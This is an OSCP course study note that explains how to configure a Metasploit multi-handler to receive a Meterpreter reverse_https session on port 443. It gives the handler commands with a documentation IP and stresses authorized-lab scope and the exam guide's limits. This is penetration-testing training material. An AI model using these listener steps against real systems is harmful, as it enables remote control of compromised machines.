---
title: "Metasploit Framework — Configure the Multi-Handler"
clip: pwk-127
tags:
  - oscp/pwk-video
  - oscp/multihandler
---
# Metasploit Framework — Configure the Multi-Handler

[← Metasploit: Generate a Windows PE Payload](126%20-%20Metasploit%20Framework%20%E2%80%94%20Generate%20a%20Windows%20PE%20Payload.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Metasploit: Port a Verified Exploit to a Module →](128%20-%20Metasploit%20Framework%20%E2%80%94%20Port%20a%20Verified%20Exploit%20to%20a%20Module.md)

**Search tags:** #oscp/clip/pwk-127 #oscp/bok/metasploit-framework #oscp/multihandler

## Contents

- [Summary](#summary)
- [Interpretation](#interpretation)
- [Exam workflow](#exam-workflow)
- [Commands](#commands)
- [References](#references)

## Summary

- A multi-handler accepts a callback; it does not generate or deliver the payload. Its payload type, `LHOST`, and `LPORT` must match the artifact exactly.
- The lesson handles `windows/meterpreter/reverse_https` on TCP/443, starts the listener, then runs the matching generated executable and receives a Meterpreter session.
- `run` confirms only that the handler is waiting. A session message confirms a callback; identify the session host and account before further action.
- The current guide permits the multi-handler under its stated exception, while Meterpreter use remains limited to one chosen target. Follow the guide and keep the example in an authorized lab.

## Interpretation

- A mismatch in payload transport, callback IP, or port prevents a handler from decoding a connection even if a socket reaches the host.
- Bind `LHOST` to the interface reachable from the target; confirm TCP/443 is available and permitted in the lab.
- Verify the incoming session belongs to the expected host. A listener banner is not a successful callback.

## Exam workflow

1. Confirm the generated artifact's exact payload name, callback address, and port; confirm the single target and lab scope.
2. Configure `exploit/multi/handler` with those values and review `show options` before starting it.
3. Start the handler, then execute the artifact only on the authorized lab target.
4. Confirm session arrival and validate host/account identity; if none arrives, check payload mismatch, callback routing, and port availability separately.
5. Close the handler/session when finished. Apply the current exam guide's Meterpreter one-target limit.

## Commands
**Master command sheet:** [master command sheet](149%20-%20PEN-200%20%E2%80%94%20Master%20Command%20Sheet.md).

**Controlled-lab listener; match it to the PWK-126 artifact.** The current guide permits the multi-handler under its stated exception, while Meterpreter remains limited to one chosen target.

```text
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_https
set LHOST 192.0.2.10
set LPORT 443
show options
run
```

`192.0.2.10` is a documentation address; replace it with the callback interface used when generating the lab payload. `PAYLOAD`, `LHOST`, and `LPORT` must match exactly. A session appears only if the authorized lab payload connects.


## References

- [Current OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide)

[← Metasploit: Generate a Windows PE Payload](126%20-%20Metasploit%20Framework%20%E2%80%94%20Generate%20a%20Windows%20PE%20Payload.md) · [↑ Summary index](README.md) · [Docs home](../README.md) · [Metasploit: Port a Verified Exploit to a Module →](128%20-%20Metasploit%20Framework%20%E2%80%94%20Port%20a%20Verified%20Exploit%20to%20a%20Module.md)
